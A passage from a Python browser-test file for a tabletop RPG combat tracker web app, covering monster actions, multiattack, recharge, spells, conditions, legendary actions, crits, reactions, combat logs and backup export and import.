    eq((br["kind"], br["save"]["ab"], br["save"]["dc"], br["succ"], br["rech"]), ("save", 2, 11, "half", "5–6"), "save, DC, half on success, recharge")
    mu = P("mm-otyugh", "Multiattack")
    eq([(x["names"], x["count"]) for x in mu["multi"]["refs"]], [(["Bite"], 1), (["Tentacle"], 2)], "multiattack counts")
    sp = P("mm-archmage", "Spellcasting")
    eq([g["per"] for g in sp["spells"]], ["At will", "2/Day each", "1/Day each"], "spell groups")
    check("Fly" in sp["spells"][1]["list"], "per-day list")
    eq(P("mm-archmage", "Protective Magic")["uses"], {"n": 3, "per": "Day"}, "3/Day read from the name")
    # turn card: Rend sits inside Multiattack, not as its own card
    c = a.mon("mm-green-dragon-wyrmling")[0]; a.pc("Hero")
    a.e(f"S.turnId={c};ui.cardOpen=true;renderBoard()")
    eq(a.e("document.querySelectorAll('#turn .acts2 > .a').length"), 2, "two cards: Rend and Poison Breath (Multiattack is a line, not a card)")
    eq(a.e("document.querySelectorAll('#turn .mp').length"), 2, "Rend has two Multiattack uses")
    check("Recharge 5–6" in a.pg.inner_text('#turn'), "recharge shown as a tag")
    check("The dragon makes two Rend attacks." in a.e("document.querySelector('#turn .mline').textContent"), "full Multiattack sentence shown")
    # Gloom Watcher (made up): Gaze Rays is its own wide card with one sub-card per ray; Bite stays separate
    a.e("S.list=[];renderBoard()"); bh = a.mon("tb-gloom-watcher")[0]; a.pc("Hero2")
    a.e(f"S.turnId={bh};ui.cardOpen=true;renderBoard()")
    eq(a.e("document.querySelectorAll('#turn .a.wide .nest > .a.na').length"), 10, "ten rays as sub-cards")
    eq(a.e("document.querySelectorAll('#turn [data-act=ray]').length"), 10, "each ray has its own Use")
    for r in (0, 3, 7):
        a.click(f'#turn [data-act=ray][data-r="{r}"]')
        a.e("var t=S.list.find(function(c){return c.kind==='pc'});ui.sel={};ui.sel[t.id]=true;renderPad()")
        a.click('#pad [data-act=papply]')
    eq(a.e("document.querySelectorAll('#turn [data-act=ray]').length"), 3, "after three rays only the used ones (to undo) remain tappable")
    check(a.e("document.querySelector('#turn .acts2').textContent.indexOf('Bite')<0"), "Bite hidden: the action went to Multiattack")
    a.e(f"S.stat='mm-archmage';S.statC=null;S.tab='stat';ui.drawer=true;renderDrawer()")
    t = a.pg.inner_text('#drawer').lower(); check("2/day each" in t and "3/day" in t, "stat block shows spell groups and limits")
    check(not a.errors, a.errors)


@test
@test_book
def action_economy_hides_used(b):
    a = App(b)
    d = a.mon("mm-green-dragon-wyrmling")[0]; h = a.pc("Hero")
    a.e(f"S.list.forEach(function(c){{c.init=c.id==={d}?20:5}});renderBoard()")
    a.click('[data-act="next"]'); a.e("ui.cardOpen=true;renderBoard()")
    eq(a.e("S.turnId"), d, "dragon's turn")
    a.click('#turn [data-act="use"][data-i="a2"]')   # Poison Breath: pick a target, apply
    a.e(f"ui.sel={{}};ui.sel[{h}]=true;renderPad()"); a.click('#pad [data-act=papply]')
    t = a.pg.inner_text('#turn')
    check(a.e("document.querySelector('#turn .acts2').textContent.indexOf('Rend')<0"), "other action cards hidden once the action is used")
    check("Used" in t and "Poison Breath" in t, "the used card stays, marked Used")
    a.click('[data-act="next"]'); a.click('[data-act="next"]')
    eq(a.e("S.turnId"), d, "back to the dragon")
    t = a.pg.inner_text('#turn')
    check("Rend" in a.e("document.querySelector('#turn .acts2').textContent"), "action available again next turn")
    check("recharging" in t, "spent recharge listed, not shown as a card")
    a.click('#turn .hidl [data-act="unuse"]'); check("Poison Breath" in a.e("document.querySelector('#turn .acts2').textContent"), "tap when recharged brings it back")
    # per-day spells count per encounter; Start combat resets
    a.e("S.list=[];S.turnId=null;renderBoard()"); m = a.mon("tb-vault-magus")[0]; a.pc("Hero3")
    a.e(f"S.turnId={m};ui.cardOpen=true;renderBoard()")
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    a.click('#turn [data-act="cast"][data-s="Cone of Cold"]')
    check("DC 17 Con save" in a.pg.inner_text('#pad'), "Cone of Cold: save and DC from the caster")
    eq(a.e("[ui.amt,ui.dtype]"), [54, "cold"], "level 9 version: 12d8 → 54 cold preloaded")
    a.click('#pad [data-act=tchip]'); a.click('#pad [data-act=papply]')
    eq(a.e(f"findC({m}).uses['sp:Cone of Cold']"), 1, "1/Day spell spent")
    check(a.e("!!document.querySelector('#turn .spc.out')"), "spent spell struck through")
    eq(a.e(f"findC({m}).ue.a"), "a1", "casting uses the action")
    a.e("S.turnId=null;nextTurn();renderBoard()")
    eq(a.e(f"(findC({m}).uses||{{}})['sp:Cone of Cold']||0"), 0, "new encounter (Start combat) resets daily uses")
    # Chimera: Fire Breath replaces the Claw attack specifically
    a.e("S.list=[];renderBoard()"); ch = a.mon("mm-chimera")[0]; a.pc("Hero4")
    a.e(f"S.turnId={ch};ui.cardOpen=true;renderBoard()")
    a.click('#turn [data-act=mrep]')
    a.e(f"ui.sel={{}};ui.sel[S.list.find(function(c){{return c.kind==='pc'}}).id]=true;renderPad()"); a.click('#pad [data-act=papply]')
    claw = a.e("(function(){var A=actsOf(MON.find(function(m){return m.id==='mm-chimera'})),P=mPools(A);return mLeft(findC(" + str(ch) + "),P,poolOf(P,'Claw'))})()")
    eq(claw, 0, "Fire Breath used up the Claw attack")
    eq(a.e(f"findC({ch}).spent.a3||findC({ch}).spent[Object.keys(findC({ch}).spent)[0]]"), True, "and spent its recharge")
    check(not a.errors, a.errors)


@test
def tap_to_use_targets(b):
    a = App(b)
    d = a.mon("mm-green-dragon-wyrmling")[0]
    h1 = a.pc("Aer", ac=13, hp=30); h2 = a.pc("Bo", ac=16, hp=30); h3 = a.pc("Cy", ac=12, hp=30)
    a.e(f"S.turnId={d};ui.cardOpen=true;renderBoard()")
    tap = lambda i: a.e(f"document.querySelector('tr.r[data-id=\"{i}\"] td:nth-child(2)').click()")
    # save action: three targets, one saves -> one Apply
    a.click('#turn [data-act="use"][data-i="a2"]')
    check(a.pg.is_visible('#pad .tcs') and not a.pg.query_selector('#wheel'), "target chips first, wheels after")
    a.click(f'#pad [data-act=tchip][data-id="{h1}"]'); tap(h2); tap(h3)
    eq(a.e("ui.amt"), 21, "damage preloaded (average)"); eq(a.e("ui.dtype"), "poison", "type preloaded")
    a.click(f'#pad [data-act=tchip][data-id="{h2}"]')   # tap a picked chip: Saved
    a.e("ui.amt=18;renderPad()")            # the DM's roll
    a.click('#pad [data-act=papply]')
    eq([a.c(h)["hp"] for h in (h1, h2, h3)], [12, 21, 12], "failed take 18, saved take half (9)")
    check(a.e(f"!!findC({d}).spent.a2"), "recharge spent by the apply")
    a.click('[data-act="undo"]'); eq(a.c(h1)["hp"], 30, "one undo reverts damage and the use")
    check(not a.e(f"(findC({d}).spent||{{}}).a2"), "and the recharge")
    # attack via Multiattack circle: preloaded two damage parts, hit applies both
    a.click('#turn .mp.on'); a.click(f'#pad [data-act=tchip][data-id="{h1}"]')
    eq(a.e("[ui.amt,ui.dtype,ui.ex,ui.amtO,ui.dtO]"), [7, "slashing", True, 3, "poison"], "two damage parts preloaded")
    a.click('#pad [data-act=papply]')
    eq(a.c(h1)["hp"], 20, "hit: 7 slashing + 3 poison"); eq(a.e(f"findC({d}).mu[0]"), 1, "one Rend used")
    # miss: Use -> Miss, no target needed
    a.click('#turn .mp.on'); a.click('#pad [data-act=amiss]')
    check(not a.pg.is_visible('#pad'), "Miss closes the pad")
    eq((a.c(h2)["hp"], a.e(f"findC({d}).mu[0]")), (30, 2), "no damage, second Rend used")
    # cancel spends nothing
    a.e(f"findC({d}).ue={{}};findC({d}).mu={{}};findC({d}).spent={{}};renderBoard()")
    a.click('#turn [data-act="use"][data-i="a2"]'); a.click('#pad [data-act=actx]')
    check(not a.e(f"(findC({d}).spent||{{}}).a2"), "cancel spends nothing")
    # hints: prone target, melee attack
    a.e(f"findC({h3}).conds.push('Prone');renderBoard()"); a.click('#turn .mp.on'); a.click(f'#pad [data-act=tchip][data-id="{h3}"]')
    check("adv: Prone" in a.pg.inner_text('#pad'), "advantage hint")
    a.click(f'#pad [data-act=tchip][data-id="{h3}"]'); eq(a.e("Object.keys(ui.sel).length"), 0, "tapping a picked attack chip drops it")
    check(not a.errors, a.errors)


@test
def spells_grapples_legendary(b):
    a = App(b)
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    # buff spell: the Archmage's 2/Day Fly on itself (status on the picked target; the caster may target itself)
    m = a.mon("mm-archmage")[0]; h = a.pc("Aer", ac=13, hp=60); h2 = a.pc("Bo", ac=15, hp=60)
    a.e(f"S.turnId={m};ui.cardOpen=true;renderBoard()")
    a.click('#turn [data-act="cast"][data-s="Fly"]')
    check("targets get Fly" in a.pg.inner_text('#pad .acth'), "buff spell header")
    a.click(f'#pad [data-act=tchip][data-id="{m}"]'); a.click('#pad [data-act=papply]')
    check("Fly" in a.c(m)["conds"] and "Concentrating" in a.c(m)["conds"], "Fly on the caster, concentration started")
    eq(a.e(f"findC({m}).uses['sp:Fly']"), 1, "one of two Fly uses spent")
    # grapple: linked to the grappler, ends when it is Incapacitated
    a.e(f"S.list=[];S.turnId=null;renderBoard()"); h = a.pc("Aer", ac=13, hp=60)
    g = a.e("MON.find(function(m){return actsOf(m).some(function(p){return p.kind==='atk'&&p.esc&&p.conds.indexOf('Grappled')>=0&&p.sec==='a'&&!/Multiattack/.test(p.n)})}).id")
    gk = a.e(f"actsOf(MON.find(function(m){{return m.id==='{g}'}})).find(function(p){{return p.kind==='atk'&&p.esc&&p.conds.indexOf('Grappled')>=0&&p.sec==='a'}}).key")
    gc = a.mon(g)[0]; a.e(f"S.turnId={gc};ui.cardOpen=true;ui.showAll=true;renderBoard()")
    a.e(f"var b=document.querySelector('#turn [data-i=\"{gk}\"][data-act=use], #turn [data-i=\"{gk}\"].mp.on');b.click()")
    a.click(f'#pad [data-act=tchip][data-id="{h}"]'); a.click('#pad [data-act=papply]')
    check("Grappled" in a.c(h)["conds"] and a.c(h).get("gb") == gc, "grapple linked to the grappler")
    check("escape DC" in a.pg.inner_text(f'tr[data-id="{h}"]'), "escape DC on the chip")
    a.e(f"findC({gc}).conds.push('Stunned');incSync(findC({gc}),true);renderBoard()")
    check("Grappled" not in a.c(h)["conds"], "grapple ends when the grappler is Incapacitated")
    # legendary: Pounce -> Rend targeting spends 1; Commanding Presence once per round; movement-only spends at once
    a.e("S.list=[];S.turnId=null;ui.showAll=false;renderBoard()")
    d = a.mon("mm-adult-red-dragon")[0]; p1 = a.pc("Aer", ac=13, hp=90); p2 = a.pc("Bo", ac=15, hp=90)
    a.e(f"findC({d}).init=20;findC({p1}).init=15;findC({p2}).init=10;renderBoard()")
    for _ in range(3): a.click('[data-act="next"]')
    a.e("[].find.call(document.querySelectorAll('#turn [data-act=lact]'),function(b){return b.textContent==='Pounce'}).click()")
    check("Rend" in a.pg.inner_text('#pad .acth'), "Pounce opens Rend")
    a.click(f'#pad [data-act=tchip][data-id="{p1}"]'); a.click('#pad [data-act=papply]')
    eq(a.c(d)["la"], 1, "legendary use spent on Apply"); check(a.c(p1)["hp"] < 90, "Rend damage applied")
    a.e("[].find.call(document.querySelectorAll('#turn [data-act=lact]'),function(b){return b.textContent==='Fiery Rays'}).click()")
    check("+12" in a.pg.inner_text('#pad .acth'), "Scorching Ray uses the dragon's +12 spell attack")
    a.click('#pad [data-act=amiss]'); eq(a.c(d)["la"], 2, "a miss also spends the use")
    check(a.e("[].find.call(document.querySelectorAll('#turn [data-act=lact]'),function(b){return b.textContent==='Fiery Rays'}).disabled"), "once per round: greyed out")
    mv = a.e("(function(){var r=MON.find(function(m){var A=actsOf(m);return A.some(function(p){return p.sec==='l'&&p.kind==='other'&&!legRef(m,A,p)&&(p.cost||1)===1;});});return r&&r.id})()")
    if mv:
        a.e("S.list=[];S.turnId=null;renderBoard()"); L = a.mon(mv)[0]; q1 = a.pc("A1"); q2 = a.pc("A2")
        a.e(f"findC({L}).init=20;findC({q1}).init=15;findC({q2}).init=10;renderBoard()")
        for _ in range(3): a.click('[data-act="next"]')
        k = a.e(f"(function(){{var m=MON.find(function(x){{return x.id==='{mv}'}}),A=actsOf(m);return A.find(function(p){{return p.sec==='l'&&p.kind==='other'&&!legRef(m,A,p)&&(p.cost||1)===1}}).key}})()")
        a.click(f'#turn [data-act=lact][data-i="{k}"]')
        check(not a.pg.is_visible('#pad'), "movement-only legendary action: no pad"); eq(a.c(L)["la"], 1, "but the use is spent")
    check(not a.errors, a.errors)


@test
def crit_log_reactions(b):
    a = App(b)
    a.e("S.envName='Bridge ambush';save()")
    d = a.mon("mm-green-dragon-wyrmling")[0]; h = a.pc("Aer", ac=13, hp=60); h2 = a.pc("Bo", ac=15, hp=60)
    a.e(f"findC({d}).init=20;findC({h}).init=10;findC({h2}).init=5;renderBoard()")
    a.click('[data-act="next"]'); a.e("ui.cardOpen=true;renderBoard()")
    # crit adds the dice again: Rend 7 (1d10+2) + 3 (1d6) -> 12 + 6
    a.click('#turn .mp.on'); a.click('#pad [data-act=acrit]')
    eq(a.e("[slot(0).v,slot(1).v]"), [12, 6], "crit preloads extra dice")
    a.click('#pad [data-act=acrit]'); eq(a.e("[slot(0).v,slot(1).v]"), [7, 3], "crit off restores")
    a.click('#pad [data-act=acrit]')
    # reaction on a picked target: Shield status + reaction used, damage as declared
    a.click(f'#pad [data-act=tchip][data-id="{h}"]'); a.click(f'#pad [data-act=trx][data-id="{h}"]')
    a.click('#pad .rxp [data-n="Shield"]')
    check("Shield" in a.pg.inner_text('#pad .tc.on'), "chip shows the reaction")
    a.click('#pad [data-act=papply]')
    eq(a.c(h)["hp"], 42, "hit as declared: 18 crit damage"); check(a.c(h)["rx"] and "Shield" in a.c(h)["conds"], "reaction used, Shield on")
    # Uncanny Dodge halves for that target
    a.click('#turn .mp.on'); a.click(f'#pad [data-act=tchip][data-id="{h2}"]'); a.click(f'#pad [data-act=trx][data-id="{h2}"]')
    a.click('#pad .rxp [data-n="Uncanny Dodge"]'); a.click('#pad [data-act=papply]')
    eq(a.c(h2)["hp"], 55, "Uncanny Dodge: 10 halved to 5")
    a.e(f"findC({d}).mu={{}};renderBoard()"); a.click('#turn .mp.on'); a.click(f'#pad [data-act=tchip][data-id="{h2}"]')
    check(not a.pg.query_selector(f'#pad [data-act=trx][data-id="{h2}"]'), "no reaction button once used"); a.click('#pad [data-act=actx]')
    # log
    L = a.e("S.logs[S.logs.length-1]")
    eq(L["name"], "Bridge ambush", "log named after the encounter")
    txt = a.e("logText()")
    check("Round 1" in txt and "Rend" in txt and "(crit)" in txt and "Shield" in txt and "Uncanny Dodge" in txt, txt)
    a.click('[data-act="endc"]') if a.pg.query_selector('[data-act="endc"]') else None
    a.e("ui.drawer=true;S.tab='data';S.dsec='sess';renderDrawer()")
    check(not a.e("document.querySelector('#drawer [data-act=logdl]').disabled"), "download button in Data tab")
    check(not a.errors, a.errors)


@test
def player_spells_and_table_line(b):
    a = App(b)
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    w = a.pc("Wiz", ac=12, hp=20, abil={"int": 16})
    a.e("var l=S.lib[S.lib.length-1];l.parsed=[{class:'wizard',subclass:'',level:3}];l.spells=['Fire Bolt','Hold Person','Mage Hand'];save()")
    g = a.mon("mm-goblin-warrior")[0]
    a.e(f"S.turnId={w};ui.cardOpen=true;ui.pcSpOpen=true;renderBoard()")
    check("save DC 13" in a.pg.inner_text('#turn .pcsp') and "+5 to hit" in a.pg.inner_text('#turn .pcsp'), "spell DC and attack from class and Int")
    check("Mage Hand" not in a.pg.inner_text('#turn .pcsp'), "spells with nothing to apply are left out")
    a.click('#turn [data-act=pcast][data-s="Hold Person"]')
    check("DC 13 Wis save" in a.pg.inner_text('#pad .acth'), "Hold Person: DC 13 Wis")
    a.click(f'#pad [data-act=tchip][data-id="{g}"]')
    check("Wis" in a.pg.inner_text('#pad .tc.on'), "monster's Wis save bonus on the chip")
    a.click('#pad [data-act=papply]')
    cs = a.c(g)["conds"]
    check("Hold Person" in cs and "Paralyzed" in cs, cs); check("Concentrating" in a.c(w)["conds"], "player concentrates")
    # monster save action: table view shows DC + ability, then each player's damage
    d = a.mon("mm-green-dragon-wyrmling")[0]; p2 = a.pc("Bo", hp=40)
    a.e(f"S.turnId={d};renderBoard()"); a.click('#turn [data-act="use"][data-i="a2"]'); a.click(f'#pad [data-act=tchip][data-id="{p2}"]')
    a.pg.wait_for_timeout(50)
    check("DC 11 Constitution saving throw" in a.e("S.ann.h") and "Bo" in a.e("S.ann.h"), "announces the save and who rolls")
    a.e("ui.amt=20;renderPad()"); a.click('#pad [data-act=papply]')
    check("20 poison damage" in a.e("S.ann.h"), a.e("S.ann.h"))
    a.click('[data-act="present"]'); check(a.pg.is_visible('#ann') and "20 poison damage" in a.pg.inner_text('#ann'), "line shown in table view")
    check(not a.errors, a.errors)


@test
def wheel_tap_to_type(b):
    a = App(b)
    m = a.mon("mm-goblin-warrior")[0]
    a.select(m); a.e("ui.amt=3;renderPad()")
    a.pg.wait_for_selector('#wheel')
    check(not a.pg.is_visible('#amtin'), "no separate number box")
    a.e("document.querySelector('#wheel .wi[data-n=\"5\"]').click()")
    eq(a.e("ui.amt"), 5, "tapping a number picks it")
    check(not a.pg.is_visible('#amtin'), "picking a number does not open typing")
    a.e("document.querySelector('#wheel .wi[data-n=\"5\"]').click()")
    check(a.pg.is_visible('#amtin'), "tapping the middle number opens typing")
    a.pg.keyboard.type("47")
    eq(a.e("ui.amt"), 47, "typed amount")
    a.pg.keyboard.press("Enter")
    check(not a.pg.is_visible('#amtin'), "Enter closes typing")
    a.pg.wait_for_timeout(400)
    a.e("var w=document.getElementById('wheel');ui.ignoreUntil=0;w.scrollTop=12*44;w.dispatchEvent(new Event('scroll'))")
    eq(a.e("ui.amt"), 12, "scrolling still changes the amount")
    check(not a.errors, a.errors)


@test
@test_book
def own_file_spells_and_aliases(b):
    a = App(b)
    a.pg.wait_for_function("window.__e('REF&&REF.spells.length>0')")
    check(a.e("REF.spells.some(function(x){return x.n==='Maw of Night'&&x.src==='test-book.json';})"), "spell from the file loaded")
    h = a.e("rich('The vampire casts Maw of Night (level 5 version). The dragon casts Zed\u2019s Acid Arrow.')")
    check('data-n="Maw of Night"' in h and 'Zed' in h and 'Acid Arrow</a>' in h, h)
    a.e("ui.drawer=true;S.tab='ref';ui.ref=null;ui.rq='';renderDrawer()")
    names = a.pg.inner_text('#refl')
    check("Zed" not in names, "aliases hidden from the unfiltered list")
    a.pg.fill('#refq', 'zed')
    check("Zed" in a.pg.inner_text('#refl'), "aliases found by search")
    a.e("ui.ref='Maw of Night';renderDrawer()"); check("Source: your file test-book.json" in a.pg.inner_text('#drawer'), "the entry names its file")
    check(not a.errors, a.errors)


@test
@test_book
def rays_upcast_casts_eyerays_stages(b):
    a = App(b)
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    w = a.pc("Wiz", ac=12, hp=30, abil={"int": 16})
    a.e("var l=S.lib[S.lib.length-1];l.level=7;l.parsed=[{class:'wizard',subclass:'',level:7}];l.spells=['Scorching Ray','Magic Missile','Fireball','Sleep'];save()")
    g = a.mon("mm-goblin-warrior")[0]
    a.e(f"S.turnId={w};ui.cardOpen=true;ui.pcSpOpen=true;renderBoard()")
    # 1. Scorching Ray: three rays, one target pick each (same target allowed); 2. slot 3 gives a fourth
    a.click('#turn [data-act=pcast][data-s="Scorching Ray"]')
    check("1 of 3" in a.pg.inner_text('#pad .acth'), a.pg.inner_text('#pad .acth'))
    a.click('#pad [data-act=aslot][data-d="1"]')
    check("1 of 4" in a.pg.inner_text("#pad .acth") and "(slot 3)" in a.pg.inner_text("#pad .acth"), a.pg.inner_text("#pad .acth"))
    hp0 = a.c(g)["hp"]
    for _ in range(4):
        a.click(f'#pad [data-act=tchip][data-id="{g}"]'); a.e("ui.amt=1;renderPad()"); a.click('#pad [data-act=papply]')
    eq(a.c(g)["hp"], hp0 - 4, "four separate hits on the same target"); check(not a.e("ui.act"), "done after the last ray")
    a.click('#turn [data-act=pcast][data-s="Fireball"]'); eq(a.e("ui.amt"), 28, "Fireball 8d6 average")
    a.click('#pad [data-act=aslot][data-d="1"]'); eq(a.e("ui.amt"), 31, "slot 4: 9d6"); a.click('#pad [data-act=actx]')
    # 3. Oni: the Invisibility bonus action has a cast token and Use casts it on itself
    a.e("S.list=[];renderBoard()"); o = a.mon("mm-oni")[0]; a.e(f"S.turnId={o};ui.cardOpen=true;renderBoard()")
    check(a.pg.query_selector('#turn [data-act=cast][data-i="b0"]'), "cast token on the bonus action")
    a.click('#turn [data-act=use][data-i="b0"]')
    check(a.e(f"ui.sel[{o}]"), "self picked"); a.click('#pad [data-act=papply]')
    check("Invisible" in a.c(o)["conds"] and a.c(o)["ue"].get("b") == "b0", "Invisible, bonus action used")
    # 4. Gloom Watcher Glare: pick the ray result, then target and apply
    a.e("S.list=[];S.turnId=null;renderBoard()"); bh = a.mon("tb-gloom-watcher")[0]; p1 = a.pc("Aer", hp=60); p2 = a.pc("Bo", hp=60)
    a.e(f"findC({bh}).init=20;findC({p1}).init=15;findC({p2}).init=10;renderBoard()")
    for _ in range(3): a.click('[data-act="next"]')
    a.e("[].find.call(document.querySelectorAll('#turn [data-act=lact]'),function(b){return b.textContent==='Glare'}).click()")
    check(a.pg.query_selector('#turn [data-act=lray]'), "ray picker shown")
    a.e("[].find.call(document.querySelectorAll('#turn [data-act=lray]'),function(b){return /Stonebind/.test(b.textContent)}).click()")
    check("DC 16 Con" in a.pg.inner_text('#pad .acth'), a.pg.inner_text('#pad .acth'))
    a.click(f'#pad [data-act=tchip][data-id="{p1}"]'); a.click('#pad [data-act=papply]')
    eq(a.c(bh)["la"], 1, "legendary use spent"); check("Restrained" in a.c(p1)["conds"], "first failure: Restrained")
    # 5. on Aer's turn: failed again -> Petrified instead of Restrained
    a.e(f"S.turnId={p1};renderBoard()")
    a.click('#turn [data-act=stg][data-r="f"]'); cs = a.c(p1)["conds"]
    check("Petrified" in cs and "Restrained" not in cs and "Incapacitated" in cs, cs)
    # Sleep: Incapacitated, then failed second save -> Unconscious (ends with Sleep)
    a.e("S.list=[];S.turnId=null;renderBoard()"); w = a.pc("Wiz2", ac=12, hp=30)
    a.e("var l=S.lib[S.lib.length-1];l.level=3;l.parsed=[{class:'wizard',subclass:'',level:3}];l.spells=['Sleep'];save()")
    g = a.mon("mm-goblin-warrior")[0]; a.e(f"S.turnId={w};ui.cardOpen=true;ui.pcSpOpen=true;renderBoard()")
    a.click('#turn [data-act=pcast][data-s="Sleep"]'); a.click(f'#pad [data-act=tchip][data-id="{g}"]'); a.click('#pad [data-act=papply]')
    check("Sleeping" in a.c(g)["conds"] and "Incapacitated" in a.c(g)["conds"], a.c(g)["conds"])
    a.e(f"S.turnId={g};renderBoard()"); a.click('#turn [data-act=stg][data-r="f"]')
    check("Unconscious" in a.c(g)["conds"], a.c(g)["conds"])
    a.e(f"var c=findC({g});c.conds.splice(c.conds.indexOf('Sleeping'),1);linkSweep(c);renderBoard()")
    check("Unconscious" not in a.c(g)["conds"], "Unconscious ends with Sleep")
    check(not a.errors, a.errors)


@test
def hex_riders_and_turn_ticks(b):
    a = App(b)
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    w = a.pc("Lock", ac=12, hp=30, abil={"cha": 16})
    a.e("var l=S.lib[S.lib.length-1];l.level=5;l.parsed=[{class:'warlock',subclass:'',level:5}];l.spells=['Eldritch Blast'];save()")
    g = a.mon("mm-ogre")[0]; o2 = a.mon("mm-ogre")[0]
    # Hex added on the warlock's turn is linked to the warlock
    a.e(f"S.turnId={w};var t=findC({g});t.conds.push('Hexed');ccSet(t,'Hexed');ui.cardOpen=true;ui.pcSpOpen=true;renderBoard()")
    a.click('#turn [data-act=pcast][data-s="Eldritch Blast"]')
    check("1 of 2" in a.pg.inner_text('#pad .acth'), "level 5: two beams")
    eq(a.e("spellData('Fire Bolt',{clv:5}).dmg[0].dice"), "2d10", "cantrip upgrade at level 5")
    a.click(f'#pad [data-act=tchip][data-id="{g}"]')
    check(a.pg.query_selector('#pad [data-rv="Hexed"]'), "Hex rider row on a hexed target")
    eq(a.e("+document.querySelector('#pad [data-rv=Hexed]').value"), 0, "default 0")
    hp0 = a.c(g)["hp"]
    a.e("ui.amt=5;renderPad()"); a.pg.fill('#pad [data-rv="Hexed"]', "4"); a.click('#pad [data-act=papply]')
    eq(a.c(g)["hp"], hp0 - 9, "beam 1: 5 force + 4 necrotic")
    eq(a.e("ui.rv.Hexed||0"), 0, "beam 2 starts at 0")
    a.click(f'#pad [data-act=tchip][data-id="{o2}"]')
    check(not a.pg.query_selector('#pad [data-rv="Hexed"]'), "no rider on an unhexed target"); a.click('#pad [data-act=actx]')
    # Burning: tap the start-of-turn effect -> creature selected, 1d4 fire preloaded
    a.e(f"S.turnId={o2};findC({o2}).conds.push('Burning');renderBoard()")
    a.click('#turn [data-act=tick][data-c="Burning"]')
    check(a.e(f"!!ui.sel[{o2}]") and a.e("ui.dtype") == "fire" and a.e("ui.amt") == 2, "Burning preloaded")
    check(not a.errors, a.errors)


@test
@test_book
def damage_ends_and_save_ends(b):
    a = App(b)
    a.e("refLoad()"); a.pg.wait_for_function("window.__e('REF && REF.spells && REF.spells.length') > 0")
    w = a.pc("Wiz", ac=12, hp=30)
    a.e("var l=S.lib[S.lib.length-1];l.level=9;l.parsed=[{class:'cleric',subclass:'',level:9}];l.spells=['Sleep','Hold Person','Flame Strike'];save()")
    g = a.mon("mm-goblin-warrior")[0]; h = a.mon("mm-bandit")[0] if a.e("!!MON.find(function(m){return m.id==='mm-bandit'})") else a.mon("mm-goblin-warrior")[0]
    a.e(f"S.turnId={w};ui.cardOpen=true;ui.pcSpOpen=true;renderBoard()")
    # Flame Strike: both damage parts preloaded
    a.click('#turn [data-act=pcast][data-s="Flame Strike"]')
    check(a.e("ui.ex") and a.e("ui.dtype") == "fire" and a.e("ui.dtO") == "radiant", "fire + radiant"); a.click('#pad [data-act=actx]')
    # Sleep ends on damage (and the Unconscious it led to)
    a.click('#turn [data-act=pcast][data-s="Sleep"]'); a.click(f'#pad [data-act=tchip][data-id="{g}"]'); a.click('#pad [data-act=papply]')
    a.e(f"S.turnId={g};renderBoard()"); a.click('#turn [data-act=stg][data-r="f"]')
    check("Unconscious" in a.c(g)["conds"], a.c(g)["conds"])
    a.select(g); a.pad("dmg", 1)
    cs = a.c(g)["conds"]; check("Sleeping" not in cs and "Unconscious" not in cs and "Incapacitated" not in cs, cs)
    # Hold Person: end-of-turn save reminder, Saved ends it (and Paralyzed)
    a.e(f"S.turnId={w};renderBoard()")
    a.click('#turn [data-act=pcast][data-s="Hold Person"]'); a.click(f'#pad [data-act=tchip][data-id="{h}"]'); a.click('#pad [data-act=papply]')
    a.e(f"S.turnId={h};renderBoard()")
    check("Hold Person" in a.pg.inner_text('#turn'), "save reminder shown")
    a.click('#turn [data-act=stg][data-r="f"]'); check("Paralyzed" in a.c(h)["conds"], "failed: still held")
    a.click('#turn [data-act=stg][data-r="s"]'); cs = a.c(h)["conds"]
    check("Hold Person" not in cs and "Paralyzed" not in cs, cs)
    # Slumber Ray: Unconscious ends on damage; Stiffening Ray repeats its save
    bh = a.mon("tb-gloom-watcher")[0]; p1 = a.pc("Aer", hp=60)
    A = "actsOf(MON.find(function(m){return m.id==='tb-gloom-watcher'})).find(function(p){return p.table}).table.rows"
    eq(a.j(A + ".map(function(r){var d=parseAct(r.n,r.t,'a');return d.stage?d.stage.from:''})[1]"), "Paralyzed", "Stiffening Ray: save ends")
    eq(a.j(A + ".map(function(r){return parseAct(r.n,r.t,'a').dend||''})[6]"), ["Unconscious"], "Slumber Ray: ends on damage")
    check(not a.errors, a.errors)


@test
def effect_templates_and_full_backup(b):
    a = App(b)
    a.e("S.sub='effects';S.tab='add';ui.drawer=true;renderDrawer()")
    a.e("[].find.call(document.querySelectorAll('[data-act=fxtpl]'),function(x){return x.textContent==='Poison gas'}).click()")
    eq(a.e("ui.fx.dd+' '+ui.fx.dt+' '+ui.fx.st"), "2d8 poison Poisoned", "template fills the form")
    a.e("ui.fx.name='Swamp gas';renderDrawer()"); a.click('[data-act="fxsave"]')
    eq(a.e("S.fxLib.length"), 1, "saved as template")
    # one backup file restores templates, encounters and monster files
    a.e("CUSTOM=[{name:'hb.json',monsters:[{id:'hb-x',name:'Test Blob',ac:9,hp:5,abil:[1,1,1,1,1,1]}]}];saveCustom();S.enc=[{id:'e1',name:'Ambush',list:[]}];save()")
    a.e("S.tab='data';S.dsec='bak';renderDrawer()")
    check("Backup" in a.pg.inner_text('#drawer') and "Sources" in a.pg.inner_text('#drawer .dh'), "grouped Data menu")
    with a.pg.expect_download() as dl:
        a.click('[data-act="export"]')
    path = os.path.join(tempfile.mkdtemp(), "all.json"); dl.value.save_as(path)
    eq(len(json.load(open(path))["monsterFiles"]), 1, "monster files in the backup")
    a.e("S.fxLib=[];S.enc=[];CUSTOM=[];saveCustom();save()")
    with a.pg.expect_navigation():
        a.pg.set_input_files("#impfile", path)
    a.pg.wait_for_function("window.STARTED === true")
    eq(a.e("S.fxLib.length+' '+S.enc.length+' '+CUSTOM.length"), "1 1 1", "all restored")
    check(a.e("!!MON.find(function(m){return m.id==='hb-x'})"), "monster file merged after reload")


@test
def party_groups(b):
    a = App(b)
    a.e("S.lib=[{id:'l1',name:'Aer',ac:13,hp:14,ib:2},{id:'l2',name:'Bo',ac:15,hp:20,ib:0},{id:'l3',name:'Cy',ac:12,hp:9,ib:1}];S.atTable={};S.tab='add';S.sub='party';ui.drawer=true;save();renderDrawer()")
